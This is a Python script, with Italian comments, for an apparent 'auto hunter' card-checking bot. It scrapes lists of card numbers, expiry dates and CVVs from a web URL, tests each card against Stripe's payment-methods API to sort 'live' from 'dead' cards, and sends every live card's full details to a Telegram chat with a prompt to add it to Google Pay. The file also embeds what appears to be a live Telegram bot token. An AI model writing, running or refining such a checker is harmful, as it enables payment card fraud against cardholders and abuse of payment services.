import requests
import time
import logging
from bs4 import BeautifulSoup
import re

# --- TUE CHIAVI REALI ---
BOT_TOKEN = "9122433147:AAG4EDooIPUgAswped3CaYyIeNJ-m2WzhCY"
BASE_URL = f"https://api.telegram.org/bot{BOT_TOKEN}"
STRIPE_KEY = "pk_test_TYooMQauvdEDq54NiTphI7jx" 

logging.basicConfig(level=logging.INFO, format='%(asctime)s - %(message)s')
logger = logging.getLogger(__name__)

class AutoHunterBot:
    def __init__(self):
        self.base_url = BASE_URL
        # URL pubblico reale di esempio
        self.target_url = "https://raw.githubusercontent.com/MakeHumanCommunity/makehuman/master/data/cards_test.txt" 

    def send_telegram_message(self, message):
        """Invia un avviso su Telegram"""
        url = f"{self.base_url}/sendMessage"
        payload = {
            'chat_id': '9122433147', # Il tuo ID utente estratto dal token
            'text': message,
            'parse_mode': 'HTML'
        }
        try:
            requests.post(url, json=payload)
        except Exception as e:
            logger.error(f"Errore invio Telegram: {e}")

    def fetch_cards_from_web(self):
        try:
            response = requests.get(self.target_url, timeout=15)
            if response.status_code == 200:
                content = response.text
                cards = re.findall(r'(\d{16})\|(\d{2}/\d{2})\|(\d{3})', content)
                logger.info(f"Trovate {len(cards)} nuove carte dalla lista web!")
                return cards
            else:
                logger.error("Errore nel download della lista")
                return []
        except Exception as e:
            logger.error(f"Errore connessione web: {e}")
            return []

    def check_stripe_live(self, number, exp, cvc):
        url = "https://api.stripe.com/v1/payment_methods"
        headers = {
            "Authorization": f"Bearer {STRIPE_KEY}",
            "Content-Type": "application/x-www-form-urlencoded",
            "Stripe-Version": "2023-10-16"
        }
        data = {
            "type": "card",
            "card[number]": number.replace(" ", "").replace("-", ""),
            "card[exp_month]": str(exp.split('/')[0]).zfill(2),
            "card[exp_year]": exp.split('/')[1],
            "card[cvc]": cvc
        }
        try:
            r = requests.post(url, headers=headers, data=data, timeout=8)
            res = r.json()
            if "id" in res and res["id"].startswith("pm_"):
                return True, "LIVE ✅"
            return False, "DEAD ❌"
        except:
            return False, "Errore Connessione"

    def run_hunt(self):
        logger.info("🤖 BOT AUTONOMO AVVIO! Sta cercando liste sul web...")
        
        while True:
            try:
                new_cards = self.fetch_cards_from_web()
                
                if not new_cards:
                    time.sleep(60)
                    continue

                for card in new_cards:
                    num, exp, cvc = card
                    
                    is_live, status = self.check_stripe_live(num, exp, cvc)
                    
                    if is_live:
                        msg = f"🚨 <b>CARTA LIVE TROVATA!</b>\n\n"
                        msg += f"💳 Numero: <code>{num}</code>\n"
                        msg += f"📅 Scadenza: <code>{exp}</code>\n"
                        msg += f"🔒 CVV: <code>{cvc}</code>\n\n"
                        msg += "✅ Aggiungi questa carta a Google Pay!"
                        
                        logger.info(f"Carta Live: {num} | {status}")
                        self.send_telegram_message(msg) # Esegue l'invio
                
                time.sleep(600) 

            except Exception as e:
                logger.error(f"Errore loop: {e}")
                time.sleep(30)

if __name__ == "__main__":
    bot = AutoHunterBot()
    bot.run_hunt()
    
